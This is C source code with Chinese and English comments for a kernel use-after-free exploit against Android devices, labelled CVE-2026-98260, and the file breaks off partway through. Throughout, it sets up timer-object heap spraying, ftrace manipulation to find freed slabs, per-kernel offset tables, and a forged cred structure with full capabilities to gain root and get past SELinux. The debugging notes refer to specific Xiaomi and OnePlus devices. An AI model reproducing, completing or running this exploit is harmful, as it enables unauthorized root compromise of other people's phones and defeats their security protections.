/*
 * CVE-2026-98260 UAF Exploit - standalone build
 *
 * Offsets come from kernel_table.c (compile-time values in kernel_offsets.h),
 * no runtime profile input.
 */

#define _GNU_SOURCE 1
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

/* bionic/glibc 的 waitid si_code；缺失时按 Linux 值兜底 */
#ifndef CLD_EXITED
#define CLD_EXITED 1
#endif
#ifndef CLD_KILLED
#define CLD_KILLED 2
#endif

// get offset table from kernel_table.c
#include "calib.h"
#include "kernel_table.h"
#include "kernel_offsets.h"
#include "kprobe.h"
#include "load_module_guard.h"
#include "oneplus_bypass_bridge.h"
#include "patch_json.h"

/*
 * 整棵进程树统一的 comm（task->comm，即 /proc/<pid>/comm 与 ps -o comm 显示的名字）。
 *
 * 长度限制：TASK_COMM_LEN = 16，含结尾 NUL，所以可见字符最多 15 个。
 * "skroot_cve98260" 正好 15 个，完整显示，不会被截断。
 *
 * 整棵进程树（主进程、race child、cred child、页保管者、脚本 shell）必须
 * 全部叫这一个名字：内核驱动按 comm 做后续处理，出现任何别名都会被漏掉。
 *
 * comm 与 cmdline 无关：prctl 只改 comm，/proc/<pid>/cmdline 仍是原始 argv。
 * 改名后子进程在 fork/clone 时自动继承，只有 execve 会把它重置成被执行文件的
 * basename，所以凡是 exec 出去的地方都要单独处理（见 root_script_runner）。
 */
#define SKROOT_COMM "skroot_cve98260"

/*
 * 编译期断言：TASK_COMM_LEN = 16，超过 15 个字符会被内核截断，而
 * oom_immune_family() 用 strncmp(comm, SKROOT_COMM, sizeof - 1) 做前缀匹配，
 * 名字一长就永远比不中、一个进程都免疫不到。改宏的时候直接编译报错，
 * 比跑完发现 ok=0 再回头查强。
 */
typedef char skroot_comm_len_check[(sizeof(SKROOT_COMM) - 1 <= 15) ? 1 : -1];

/*
 * 脚本跑完时打给外层 adb shell 会话的结束标志，必须和
 * GuideScripts.DONE_MARKER（PermissionManager）一致。
 *
 * 只能由 root_script_runner 打：调用方（guide 脚本）是用 `"$SO_PATH" auto ...`
 * 前台等本进程退出来判断结束的，而本进程成功后要常驻钉住 fake cred 所在的页，
 * 永远不返回，那边就永远打不到结束标志。脚本真正结束的时刻只有这里知道。
 */
#define SKROOT_DONE_MARKER "__SKROOT_HOTLOAD_DONE__"
#define TMP_DIR "/data/local/tmp/.skroot_cve98260"

static void rename_self_comm(void)
{
	(void)prctl(PR_SET_NAME, SKROOT_COMM, 0, 0, 0);
}

/* nezha 方法：KO_TIMER_ALLOC_PROBE_OFF != 0 时，timer victim 用 kprobe
 * do_timer_create+<off> 读 %x19，不再解析 raw trace 的 kmem_cache_alloc call_site/ptr。 */
static struct kprobe_session g_ksession;

#define TRACE "/sys/kernel/tracing"
#define TRIGGER TRACE "/events/kmem/rss_stat/trigger"
#define CPU0_TRACE TRACE "/per_cpu/cpu0/trace"
/* 只有在 calibrate_page_offset() 成功后才非 0；失败时进程直接退出。 */
static uint64_t g_page_offset;

// runtime offset table (from kernel_table)
static uint64_t TIMER_LINK;
static uint64_t CRED_LINK;
static uint64_t SELINUX_LINK;
static uint64_t LINK_USER_NS;
static uint64_t LINK_ROOT_USER;
static uint64_t LINK_GROUPS;
static uint64_t LINK_UCOUNTS;
static uint32_t TASK_CRED;
static uint32_t TASK_STRUCT_SIZE;
static uint32_t KITIMER_NODE;
static uint64_t KITIMER_SIZE;
/* call-site of the task_struct slab allocation inside copy_process (0 = unknown) */
static uint64_t TASK_ALLOC_LINK;
/*
 * Forged-cred layout (B4): all offsets come from the profile (blob v4) so the
 * empty cred page matches whatever KMI the device runs. android15-8 values:
 *   size=184 uid@8 caps 48/56/64/72/80 security@128 user@136 ns@144 uc@152 grp@160
 * android13-8/android14-11 (5.15/6.1) are 8 bytes tighter: size=176 uid@4,
 * caps 40/48/56/64/72, security@120, user@128, ns@136, uc@144, grp@152.
 */
static uint32_t CRED_PLANT_SIZE;
static uint32_t CRED_UID_OFF;
static uint32_t CRED_OFF_CAP_INH, CRED_OFF_CAP_PERM, CRED_OFF_CAP_EFF;
static uint32_t CRED_OFF_CAP_BSET, CRED_OFF_CAP_AMB;
static uint32_t CRED_OFF_SELINUX, CRED_OFF_ROOT_USER;
static uint32_t CRED_OFF_USER_NS, CRED_OFF_UCOUNTS, CRED_OFF_GROUPS;

/*
 * 伪造 cred 一律放在 k_itimer 的 timerqueue_node 之后 CVE98260_CRED_NODE_DELTA
 * 字节处，两者不重叠：overlap 布局会让定时器清理死循环（见 init_offsets 的说明）。
 */
static uint64_t g_slide = UINT64_C(0);
static int g_slide_given;
#define FULLCAP UINT64_C(0x1ffffffffff)

/*
 * ---- 运行期几何：页大小 / k_itimer slab order / skb_shared_info ----
 *
 * KO_PAGE_SHIFT         : 运行期用 sysconf(_SC_PAGESIZE) 覆盖
 *                         （4K->12，16K->14，64K->16）；12 只是兜底
 * KO_KITIMER_SLAB_ORDER : slub calculate_order() 的结果，运行期读
 *                         /proc/slabinfo 的 pagesperslab；读不到保留 hint 1
 * KO_SLAB_PFNS          : 1 << order，victim slab 块占的页数
 * KO_SLAB_SIZE          : PAGE_SIZE << order（本机 0x2000），既是 victim slab
 *                         块大小，也是 8K skb head 的 kmalloc 桶大小
 * SKB_SHINFO            : SKB_DATA_ALIGN(sizeof(struct skb_shared_info))，
 *                         来自 profile 的 KO_SKB_SHINFO，本机 0x180。
 *                         注意这是本文件私有的运行期副本，不能与
 *                         kernel_offsets.h 里的全局 KO_SKB_SHINFO 同名
 *                         （同名会变成 static 声明跟随 extern 声明，编译报错）。
 *
 * slab head 的可用线性区 = KO_SLAB_SIZE - SKB_SHINFO（本机 8192-384=7808）。
 * 内核侧对应 __alloc_skb: skb->end = ksize(head) - SKB_SHINFO，
 * 超出这段的 pattern 字节不会被写进 slab（旧代码按 0x140 的 shinfo 算成
 * 7872 = 8192 - 0x140，线性区多算了 64 字节）。
 *
 * 注意 write() 的喷涂长度决定了 skb head 落哪个桶：__alloc_skb 会在 len 之外
 * 再申请 SKB_SHINFO 字节放 skb_shared_info，所以 len + SKB_SHINFO 才是 kmalloc
 * 的请求长度。具体落哪个桶按这个公式算，**不要拿日志反推**（日志的 order
 * 只能证明当时那一发是什么，不能反推 len）。
 *
 * 哪个桶更容易抢到刚 free 的块，取决于 cache 在**当前内核**上的 slab order
 * （slub calculate_order 随 cpu 数/配置变），所以 bucket 策略运行期查
 * /proc/slabinfo 现算：命中概率 ∝ 对象大小 / slab 大小²，见 pick_spray_bucket()。
 * 4K 页 + order-1 直接走 legacy（老版验证过的 8192），其余几何走 bucket；
 * 分流与强制开关见 spray_geom()。
 */
static uint32_t KO_PAGE_SHIFT = 12u;
static uint32_t KO_KITIMER_SLAB_ORDER = 1u;
#define KO_PAGE_SIZE    (1u << KO_PAGE_SHIFT)              /* 0x1000 */
#define KO_PAGE_MASK    (KO_PAGE_SIZE - 1u)                /* 0x0fff */
#define KO_SLAB_PFNS    (1u << KO_KITIMER_SLAB_ORDER)      /* 2 */
#define KO_SLAB_SIZE    (KO_PAGE_SIZE * KO_SLAB_PFNS)      /* 0x2000 */
#define KO_SLAB_MASK    (KO_SLAB_SIZE - 1u)                /* 0x1fff */

static uint32_t SKB_SHINFO = 0x180u;

/* 页大小 -> shift：4096->12，16384->14，65536->16 */
static uint32_t page_shift_from_size(size_t size)
{
	uint32_t shift = 0;

	while (((size_t)1u << shift) < size)
		shift++;
	return shift;
}

/*
 * 运行期读取 k_itimer slab 的 order：解析 /proc/slabinfo 的 pagesperslab 列。
 * 6.12 的 cache 名是 posix_timers_cache，6.6 是 posix_timers，两个都匹配。
 * pagesperslab=2 -> order=1（slab 8KB）。返回 -1 表示读不到（Android 上
 * /proc/slabinfo 常见是 0400 root），调用方保留 builder hint。
 */
static int read_kitimer_slab_order(void)
{
	FILE *f = fopen("/proc/slabinfo", "r");
	char line[256], name[64];
	unsigned long act, tot, objsz, objs, pages;

	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (sscanf(line, "%63s %lu %lu %lu %lu %lu",
			   name, &act, &tot, &objsz, &objs, &pages) != 6)
			continue;
		if (strcmp(name, "posix_timers_cache") != 0 &&
		    strcmp(name, "posix_timers") != 0)
			continue;
		fclose(f);
		if (pages == 0 || pages > 1024 || (pages & (pages - 1)))
			return -1;
		{
			int order = 0;
			while ((1ul << order) < pages)
				order++;
			return order;
		}
	}
	fclose(f);
	return -1;
}

/*
 * 顺序：kmalloc-{1,2,4,8}k 各自的 slab order。
 *
 * 之前只读了 posix_timers 的 order，就把它当成「8K skb head 桶」的 order 用。
 * 两者是**独立**的 cache，SLUB 的 calculate_order() 按 obj 大小分别算：
 *   min_objects = 4 * (fls(nr_cpus) + 1)  -> 8 核时 20，再被
 *   max_objects = 32768 / objsz 截断
 * 4K 页上 8 核常见的落点是 kmalloc-8k = order 3（32KB / 4 obj），
 * 于是 7808 字节 write() 拿的是 order-3 页，victim 的 order-1 块永远
 * 匹配不上——现象就是 logs 里 self 几千条、base 恒 0、o1=0。
 * 这里把四个桶的 order 直接打出来，别再用 timer cache 的 order 代替。
 */
static void report_kmalloc_orders(void)
{
	/* 4K 页内核最大 cache 是 8k；16K/64K 页要看到 16k/32k/64k */
	static const unsigned long want[] = { 1024, 2048, 4096, 8192, 16384, 32768 };
	enum { NW = sizeof(want) / sizeof(want[0]) };
	char got[NW][40];
	FILE *f;
	char line[256], name[64];
	unsigned long act, tot, objsz, objs, pages;

	for (int i = 0; i < NW; i++)
		got[i][0] = 0;
	f = fopen("/proc/slabinfo", "r");
	if (!f) {
		dprintf(STDOUT_FILENO, "[slab] kmalloc order: slabinfo unreadable\n");
		return;
	}
	while (fgets(line, sizeof(line), f)) {
		if (sscanf(line, "%63s %lu %lu %lu %lu %lu",
			   name, &act, &tot, &objsz, &objs, &pages) != 6)
			continue;
		if (strncmp(name, "kmalloc", 7) != 0)
			continue;
		for (int i = 0; i < NW; i++) {
			int order = 0;
			if (got[i][0] || objsz != want[i])
				continue;
			if (pages == 0 || pages > 1024 || (pages & (pages - 1)))
				break;
			while ((1ul << order) < pages)
				order++;
			snprintf(got[i], sizeof(got[i]), "%s/o%u", name, order);
			break;
		}
	}
	fclose(f);
	for (int i = 0; i < NW; i++) {
		/* 超过 kmalloc 最大 cache（2×PAGE_SIZE）的桶在本机不存在，别刷屏 */
		if (want[i] > (unsigned long)KO_PAGE_SIZE * 2u)
			break;
		dprintf(STDOUT_FILENO, "[slab] kmalloc-%luk: %s\n", want[i] >> 10,
			got[i][0] ? got[i] : "(unreadable)");
	}
}

/*
 * 两套喷涂几何，运行期二选一（也可用 SKROOT_GEOM 强制）：
 *
 * GEOM_LEGACY —— 4K 页 + k_itimer order-1（victim 块 8KB）。
 *   老版路径：write 8192，skb head 与 victim 同 order，free 后本 CPU 的
 *   下一次分配直接把整块拿回来。命中判定只看「pfn 被 alloc 过」。
 *
 * GEOM_BUCKET —— 其它页大小（16K 页 order-0 的 16K 块、order-1 的 32K 块等）。
 *   按 /proc/slabinfo 挑一个「对象大小 >= victim 块、slab 页数最省」的
 *   kmalloc 桶，写 objsz-SKB_SHINFO，并**校验命中那条 alloc 的 order**
 *   必须等于我们自己那发分配该有的 order —— 否则会把 posix_timers_cache
 *   新建 slab 误判成命中，reap 时 rb_erase 踩到活 k_itimer 直接 panic。
 *
 * SKROOT_GEOM=legacy|bucket|auto（默认 auto：4K/8K -> legacy，其余 -> bucket）
 */
enum spray_geom { GEOM_LEGACY = 0, GEOM_BUCKET = 1 };

static int spray_geom(void)
{
	const char *g = getenv("SKROOT_GEOM");

	if (g && !strcmp(g, "legacy"))
		return GEOM_LEGACY;
	if (g && !strcmp(g, "bucket"))
		return GEOM_BUCKET;
	if (KO_PAGE_SIZE == 4096u && KO_SLAB_SIZE == 8192u)
		return GEOM_LEGACY;
	return GEOM_BUCKET;
}

static int geom_supported(void)
{
	/* legacy 是 4K/8K 专用；被强制到别的几何上只警告，交给用户自己试 */
	if (spray_geom() == GEOM_LEGACY) {
		if (KO_PAGE_SIZE != 4096u || KO_SLAB_SIZE != 8192u)
			dprintf(STDOUT_FILENO,
				"[geom] warn: SKROOT_GEOM=legacy on page=%#x slab_block=%#x "
				"(expect 4K/8K), forcing anyway\n",
				KO_PAGE_SIZE, KO_SLAB_SIZE);
		return 0;
	}
	if (KO_SLAB_SIZE >= 8192u) {
		dprintf(STDOUT_FILENO,
			"[geom] strategy=bucket page=%#x slab_block=%#x order=%u\n",
			KO_PAGE_SIZE, KO_SLAB_SIZE, KO_KITIMER_SLAB_ORDER);
		return 0;
	}
	dprintf(STDOUT_FILENO,
		"[geom] unsupported: page=%#x slab_block=%#x (order=%u)\n",
		KO_PAGE_SIZE, KO_SLAB_SIZE, KO_KITIMER_SLAB_ORDER);
	return -1;
}

// initialize offset table (from kernel_table)
static int init_offsets(void) {
    const struct kernel_offsets *offsets = kernel_table_get();
    if (!offsets) {
        fprintf(stderr, "[config] error: kernel offset table not loaded\n");
        return -1;
    }
    
    TIMER_LINK = offsets->timer_link;
    CRED_LINK = offsets->cred_link;
    SELINUX_LINK = offsets->selinux_link;
    LINK_USER_NS = offsets->user_ns;
    LINK_ROOT_USER = offsets->root_user;
    LINK_GROUPS = offsets->groups;
    LINK_UCOUNTS = offsets->ucounts;
    TASK_CRED = offsets->task_cred;
    TASK_STRUCT_SIZE = offsets->task_struct_size;
    KITIMER_NODE = offsets->kitimer_node;
    KITIMER_SIZE = offsets->kitimer_size;
    TASK_ALLOC_LINK = offsets->task_alloc_link;

    /*
     * 页大小以运行期为准：sysconf(_SC_PAGESIZE) 返回的就是内核 PAGE_SIZE，
     * 覆盖编译期兜底的 12（4K->12 / 16K->14 / 64K->16）。
     */
    {
        long ps = sysconf(_SC_PAGESIZE);
        if (ps > 0 && (ps & (ps - 1)) == 0)
            KO_PAGE_SHIFT = page_shift_from_size((size_t)ps);
    }

    /*
     * 动态读取 slab order：优先 /proc/slabinfo，失败保留 hint。
     * 必须在任何 KO_SLAB_SIZE / base / pattern 计算之前完成。
     */
    {
        int dyn = read_kitimer_slab_order();
        if (dyn >= 0)
            KO_KITIMER_SLAB_ORDER = (uint32_t)dyn;
        dprintf(STDOUT_FILENO, "[config] kitimer_slab_order=%u (%s)\n",
                KO_KITIMER_SLAB_ORDER,
                dyn >= 0 ? "/proc/slabinfo" : "builder hint");
    }

    /*
     * 校准反解与喷涂共用同一套几何：page_offset 反解要把虚拟地址右移
     * PAGE_SHIFT 得 pfn，victim 块要按 KO_SLAB_SIZE 对齐。默认值是
     * 4K/8K，16K/64K 页设备必须在这里覆盖，否则算出来的 base 是错的。
     */
    calib_set_geometry(KO_PAGE_SHIFT, (uint64_t)KO_SLAB_MASK);

    /* 喷涂桶（kmalloc-8k）自己的 order，与 timer cache 的 order 无关 */
    report_kmalloc_orders();

    /*
     * SKB_SHINFO 来自 profile（builder 从 BTF 取 sizeof 再按 64 对齐）。
     * 再对齐一次是幂等的（0x180 -> 0x180）；万一 profile 给的是未对齐的
     * sizeof（0x168），这里补成 0x180，避免把线性区算大 64 字节。
     */
    {
        uint32_t raw = offsets->skb_shinfo;
        if (raw < 0x40u || raw > 0x1000u)
            dprintf(STDOUT_FILENO,
                    "[config] warn: skb_shinfo=%#x out of range, keep %#x\n",
                    raw, SKB_SHINFO);
        else
            SKB_SHINFO = (raw + 63u) & ~63u;
    }

    /* forged-cred layout（profile blob v4；老 profile 已由 kernel_table.c 补 6.6 默认值） */
    CRED_PLANT_SIZE = offsets->cred_size;
    CRED_UID_OFF = offsets->cred_uid;
    CRED_OFF_CAP_INH = offsets->cred_cap_inh;
    CRED_OFF_CAP_PERM = offsets->cred_cap_perm;
    CRED_OFF_CAP_EFF = offsets->cred_cap_eff;
    CRED_OFF_CAP_BSET = offsets->cred_cap_bset;
    CRED_OFF_CAP_AMB = offsets->cred_cap_amb;
    CRED_OFF_SELINUX = offsets->cred_off_security;
    CRED_OFF_ROOT_USER = offsets->cred_off_user;
    CRED_OFF_USER_NS = offsets->cred_off_user_ns;
    CRED_OFF_UCOUNTS = offsets->cred_off_ucounts;
    CRED_OFF_GROUPS = offsets->cred_off_groups;

    /*
     * 所有版本一律分开摆。overlap 把 node[0] 写成 node 自己，
     * timerqueue_del() 里 rb_next() 会原样返回 node —— cleanup_timers 的
     * while (head->leftmost) 永远不退出（持 sighand->siglock + 关中断），
     * 现象就是 page_freed=1 之后整机 hard lockup，与 cred->usage 宽度无关。
     * split 布局 node[0]=cred、cred[1]=node、cred[0]<=3，rb_next 才能返回 NULL。
     */
    return 0;
}

/* 伪造 cred 必须完全落在 k_itimer 本体之外，否则内核对定时器对象尾部
 * （it.cpu.* 等）的写入会把伪造 cred 打坏。返回 0 可以，-1 profile/DELTA 不匹配。 */
static int cred_split_layout_ok(void)
{
	if ((uint64_t)KITIMER_NODE + CVE98260_CRED_NODE_DELTA < KITIMER_SIZE) {
		fprintf(stderr,
			"[config] error: CVE98260_CRED_NODE_DELTA %#x puts cred inside "
			"k_itimer (node=%#x size=%#" PRIx64 ")\n",
			(unsigned)CVE98260_CRED_NODE_DELTA, KITIMER_NODE, KITIMER_SIZE);
		return -1;
	}
	return 0;
}

static void print_cfg(void)
{
	dprintf(STDOUT_FILENO, "[config] PAGE=%#" PRIx64 " TIMER=%#" PRIx64 " CRED=%#" PRIx64 " SELINUX=%#" PRIx64 "\n",
		g_page_offset, TIMER_LINK, CRED_LINK, SELINUX_LINK);
	dprintf(STDOUT_FILENO,
		"[config] cred_layout=split cred_uid=%u cred_size=%u kitimer_node=%#x kitimer_size=%#" PRIx64 "\n",
		CRED_UID_OFF, CRED_PLANT_SIZE,
		KITIMER_NODE, KITIMER_SIZE);
	dprintf(STDOUT_FILENO,
		"[page] shift=%u size=%#x kitimer_slab_order=%u slab_block=%#x\n",
		KO_PAGE_SHIFT, KO_PAGE_SIZE, KO_KITIMER_SLAB_ORDER, KO_SLAB_SIZE);
	dprintf(STDOUT_FILENO,
		"[shinfo] skb_shinfo=%#x slab_linear_end=%u\n",
		SKB_SHINFO, KO_SLAB_SIZE - SKB_SHINFO);
	if (CRED_UID_OFF != 4 && CRED_UID_OFF != 8)
		dprintf(STDOUT_FILENO,
			"[config] warn: unexpected cred_uid=%u (want 4 or 8)\n",
			CRED_UID_OFF);
}

static uint64_t slide_addr(uint64_t link)
{
	return link + g_slide;
}
/* KITIMER_NODE is a runtime offset (see init_offsets); compile-time macro no longer used */
#define NFILL 42
#define MAX_RINGS 9000
#define NVMA 50000
#ifndef F_SETPIPE_SZ
#define F_SETPIPE_SZ 1031
#endif
#ifndef WNOWAIT
#define WNOWAIT 0x01000000
#endif

static _Atomic int g_go;
static _Atomic int g_stop;
static _Atomic int g_lockers;
static _Atomic int g_in_mprotect;
static _Atomic int g_exec_tid;
static _Atomic int g_mprotect_reported;
static void *g_vmas;
static size_t g_vmalen;

struct ipc {
	atomic_int phase;
	/*
	 * armed timer 单独隔离，避免用 "第 1025 条 trace 记录" 猜 victim：
	 *   0 = idle
	 *   1 = child 已建完前 1024 个 dummy，等 parent 开采集窗口
	 *   2 = parent 已清 trace / 已装 kprobe，child 可以建 armed timer
	 *   3 = armed timer 已创建并 timer_settime
	 *   4 = parent 已取到 armed 记录，child 可以补齐剩余 1023 个 dummy
	 */
	atomic_int timers_ready;
	int exec_tid;		/* 建 timer 的 exec 线程 tid，用于过滤 trace */
	int helpers[4];
	int nhelpers;
};
static struct ipc *ipc;

static uint64_t g_all[2200];
static int g_all_n;
/*
 * page_miss 且 race child 是被 SIGKILL 的：不能 reap。
 * 此时 armed timer 的 node 还挂在已释放/被复用的页上，release_task ->
 * posix_cpu_timers_exit -> rb_erase 会踩 SLUB freelist。app 的超时不杀进程，
 * 所以把 zombie 留着，父进程继续重试；退出前如果还有 zombie，也必须 pause，
 * 绝不能让它们 reparent 给 init。
 */
static int g_leaked_zombies;
/*
 * cred 阶段成功后，fake cred 所在页必须一直被 socket 钉住：
 * 子进程 task->cred 指着它，父进程一退出/close_stream 就会释放该页，
 * 之后子进程任何 getuid/权限检查都是悬空 cred。
 */
static int g_hold_for_cred;
static uint64_t *g_ctx;
static int g_nrings;

static void on_alarm(int sig)
{
	(void)sig;
}

static int write_file_mode(const char *path, const char *text, int extra)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC | extra);
	ssize_t n;
	if (fd < 0)
		return -1;
	n = write(fd, text, strlen(text));
	close(fd);
	return n == (ssize_t)strlen(text) ? 0 : -1;
}

static int write_file(const char *path, const char *text)
{
	return write_file_mode(path, text, 0);
}

static int trigger_cmd(const char *text)
{
	if (!write_file(TRIGGER, text))
		return 0;
	return errno == EEXIST ? 0 : -1;
}

/*
 * Force the stage log down to the block device.
 *
 * A kernel panic (or a hard power loss) does not flush page cache: on 22:58 the
 * log ended mid-run and every byte after the last checkpoint came back as NUL,
 * which cost us the one piece of evidence that matters - which stage was
 * running when the device went down. fdatasync() on the inherited stdout makes
 * the probe durable. It is only called at stage boundaries, never inside the
 * reclaim/timer race windows, so it cannot perturb their timing.
 */
static void log_sync(void)
{
	(void)fdatasync(STDOUT_FILENO);
}

/*
 * trigger 软启用（enable_event:kmem:kmem_cache_alloc）只在 rss_stat
 * tracepoint 真正 emit 时才被消费。而 mm/memory.c 的 rss_stat_throttled()
 * 每 TASK_RSS_EVENTS_THRESH（=64）次才放行一次：
 *
 *     if (events < TASK_RSS_EVENTS_THRESH) return true;   // 吞掉
 *     this_cpu_write(rss_stat_events, 0); return false;   // 放行
 *
 * 只 touch 一页 = 只记 1 次 rss_stat → 约 1/64 的概率命中。leak_task() 之所以
 * 一直能成，是因为它 arm 之后还有成千上万次 fork/page-fault 把计数推过阈值；
 * 而 one_uaf() 的窗口只 fork 一次，没有后续 rss 增长来补救，trigger 没被消费，
 * kmem_cache_alloc 事实上仍是 disabled —— 这就是 exploit 阶段每个 attempt 都
 * "[uaf] captured=0 ... raw=4096" 的根因（不是地址算错，也不是写被拦）。
 *
 * 这里一次 touch 512 页，保证当场跨过阈值，trigger 立即生效。
 */
#define KICK_RSS_PAGES 512U

static int kick_rss(void)
{
	/* 低内存机型（日志里 child-cred 已经 mlockall errno=12）可能拿不到 2MB，
	 * 逐级降档：512 -> 128 -> 16 页。16 页仍能在多数情况下跨过阈值的 1/4，
	 * 最差也只是退回旧的单页行为，不会比改动前更糟。 */
	static const unsigned steps[] = { KICK_RSS_PAGES, 128U, 16U };
	unsigned s;
	int kicked = 0;
	if (write_file(TRACE "/events/kmem/rss_stat/enable", "1\n"))
		return -1;
	for (s = 0; s < sizeof(steps) / sizeof(steps[0]); s++) {
		size_t len = (size_t)steps[s] * (size_t)KO_PAGE_SIZE, i;
		volatile unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
						 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (p == MAP_FAILED)
			continue;
		for (i = 0; i < len; i += (size_t)KO_PAGE_SIZE)
			p[i] = 1;
		munmap((void *)p, len);
		kicked = 1;
		break;
	}
	if (!kicked)
		dprintf(STDOUT_FILENO, "[trace] kick_rss mmap failed, rss_stat may not fire\n");
	write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");
	return 0;
}

/*
 * Deterministic arm / disarm of kmem:kmem_cache_alloc.
 *
 * The reference implementation arms the event *indirectly*: it attaches
 * "enable_event:kmem:kmem_cache_alloc" to the kmem/rss_stat trigger, then kicks
 * rss_stat by touching a single anonymous page (kick_rss above). Whether that
 * actually arms the event depends on the per-task RSS counter crossing
 * TASK_RSS_EVENTS_THRESH -- one 4KiB touch only advances that counter by 1, so
 * on kernels/ROMs whose counter happens to sit far below the threshold the
 * trigger never fires and kmem_cache_alloc stays disabled for good.
 *
 * That is harmless for calib_a (the timer probe keeps bumping RSS thousands of
 * times afterwards, so the trigger fires sooner or later) but fatal for the
 * short-lived captures: leak_task() arms, forks once, and reads the
 * buffer immediately -- no further RSS growth, so if the trigger missed there
 * are zero kmem_cache_alloc records in the buffer. Observed reproducibly on
 * Xiaomi 2510DRK44C / M332BF, kernel 6.6.118-android15-8-g0908354dac1b:
 *     [task] hits=0 foreign=0 task=0
 *     [task] leak failed
 * (foreign==0 is the tell-tale: not "wrong pid", literally no record matched
 * the size filter, because no record was emitted at all.)
 *
 * Fix: enable the event directly. The trigger path is kept as a fallback for
 * ROMs that refuse the direct write.
 */
/*
 * Read events/kmem/kmem_cache_alloc/enable back and log it. A successful write()
 * to a tracefs event file is not proof that the event is live (it can stay
 * soft-disabled), and the only evidence we otherwise get is "hits=0", which is
 * indistinguishable from "no record of that size". Printing the mode plus the
 * read-back value makes the next failing log self-explanatory.
 */
static void report_arm(const char *mode)
{
	static const char path[] = TRACE "/events/kmem/kmem_cache_alloc/enable";
	char v[8] = "?";
	int fd = open(path, O_RDONLY | O_CLOEXEC);

	if (fd >= 0) {
		if (read(fd, v, sizeof(v) - 1) <= 0)
			v[0] = '?';
		close(fd);
	}
	v[strcspn(v, "\r\n")] = '\0';
	dprintf(STDOUT_FILENO, "[trace] kmem_cache_alloc armed=%s enable=%s\n",
		mode, v);
}

static int arm_kmem_cache_alloc(void)
{
	if (!write_file(TRACE "/events/kmem/kmem_cache_alloc/enable", "1\n")) {
		report_arm("direct");
		return 0;
	}
	if (!trigger_cmd("enable_event:kmem:kmem_cache_alloc\n") && !kick_rss()) {
		report_arm("trigger");
		return 0;
	}
	dprintf(STDOUT_FILENO,
		"[trace] kmem_cache_alloc arm failed errno=%d (direct+trigger)\n",
		errno);
	return -1;
}

static void disarm_kmem_cache_alloc(void)
{
	write_file(TRACE "/events/kmem/kmem_cache_alloc/enable", "0\n");
	trigger_cmd("disable_event:kmem:kmem_cache_alloc\n");
	kick_rss();
	trigger_cmd("!disable_event:kmem:kmem_cache_alloc\n");
	trigger_cmd("!enable_event:kmem:kmem_cache_alloc\n");
}

static void disarm(void)
{
	write_file(TRACE "/tracing_on", "0\n");
	trigger_cmd("!enable_event:kmem:kmem_cache_alloc\n");
	trigger_cmd("!enable_event:kmem:kmem_cache_free\n");
	trigger_cmd("!enable_event:kmem:mm_page_free\n");
	trigger_cmd("disable_event:kmem:kmem_cache_alloc\n");
	trigger_cmd("disable_event:kmem:kmem_cache_free\n");
	trigger_cmd("disable_event:kmem:mm_page_free\n");
	kick_rss();
	trigger_cmd("!disable_event:kmem:kmem_cache_alloc\n");
	trigger_cmd("!disable_event:kmem:kmem_cache_free\n");
	trigger_cmd("!disable_event:kmem:mm_page_free\n");
	write_file(TRACE "/events/filemap/mm_filemap_add_to_page_cache/enable", "0\n");
	write_file(TRACE "/buffer_size_kb", "7\n");
}

static void quiet_reclaim_trace(void)
{
	write_file(TRACE "/tracing_on", "0\n");
	trigger_cmd("!enable_event:kmem:mm_page_free\n");
	trigger_cmd("!enable_event:kmem:mm_page_alloc\n");
	trigger_cmd("disable_event:kmem:mm_page_free\n");
	trigger_cmd("disable_event:kmem:mm_page_alloc\n");
	kick_rss();
	trigger_cmd("!disable_event:kmem:mm_page_free\n");
	trigger_cmd("!disable_event:kmem:mm_page_alloc\n");
	write_file(TRACE "/events/filemap/mm_filemap_add_to_page_cache/enable", "0\n");
	write_file(TRACE "/buffer_size_kb", "7\n");
}

static int trace_off_on(void)
{
	if (write_file(TRACE "/tracing_on", "0\n") ||
	    write_file_mode(TRACE "/trace", "", O_TRUNC))
		return -1;
	return write_file(TRACE "/tracing_on", "1\n");
}

/*
 * 只清 trace、不动 kmem event：dummy timer 的记录全部丢掉，
 * 之后 armed timer 的 k_itimer 分配就是新窗口里唯一一条 do_timer_create 记录。
 */
static int trace_reset_window(void)
{
	if (write_file(TRACE "/tracing_on", "0\n") ||
	    write_file_mode(TRACE "/trace", "", O_TRUNC))
		return -1;
	return write_file(TRACE "/tracing_on", "1\n");
}

static uint64_t object_pfn(uint64_t ptr)
{
	return ((ptr & ~(uint64_t)KO_PAGE_MASK) - g_page_offset) >> KO_PAGE_SHIFT;
}

static int cpu_count(void);

static int pfn_in_line(const char *line, uint64_t pfn)
{
	const char *p = strstr(line, "pfn=0x");
	char *end = NULL;
	uint64_t got;
	if (!p)
		return 0;
	got = strtoull(p + 6, &end, 16);
	if (end == p + 6)
		return 0;
	return got == pfn;
}

/*
 * ------------------------------------------------------------------ trace stream
 *
 * 旧实现 trace_seen() 每次检查都 fopen() per_cpu/cpuX/trace 并从头扫整个文本
 * buffer。reclaim_stream 把 buffer 设成 64MB，8 核就是 ~512MB/次、每 200ms
 * 一次，实际延迟是秒级：等看到 mm_page_free 时 victim 页早就被别人拿走了，
 * 后面的 mm_page_alloc 检查同样要再扫一遍，所以 "hit" 的时序完全不可信。
 *
 * 改成在放行 exec（phase 4）之前就打开 per_cpu/cpuX/trace_pipe（O_NONBLOCK），
 * 只读增量文本：
 *   - free 事件不会漏：fd 在 exec/退出之前就已经打开；
 *   - 每次 pump 只处理新到的行，代价与事件量成正比，不再随 buffer 大小增长。
 *
 * 同时用 kmem:kmalloc 做回收校验：skb head 走
 *   kmalloc_reserve() -> __kmalloc_node_track_caller() -> kmem:kmalloc
 * 只有事件里的 ptr 正好落在 victim 页首，8KB pattern 才会从页首开始铺；
 * 如果 victim 是 16KB order-2 块的后半，ptr 会是 base-2，这里会直接判 miss，
 * 而不是像 mm_page_alloc 的 pfn 匹配那样把别人的分配当成自己的。
 */
#define TS_MAX_CPU 16
#define TS_BUF 16384
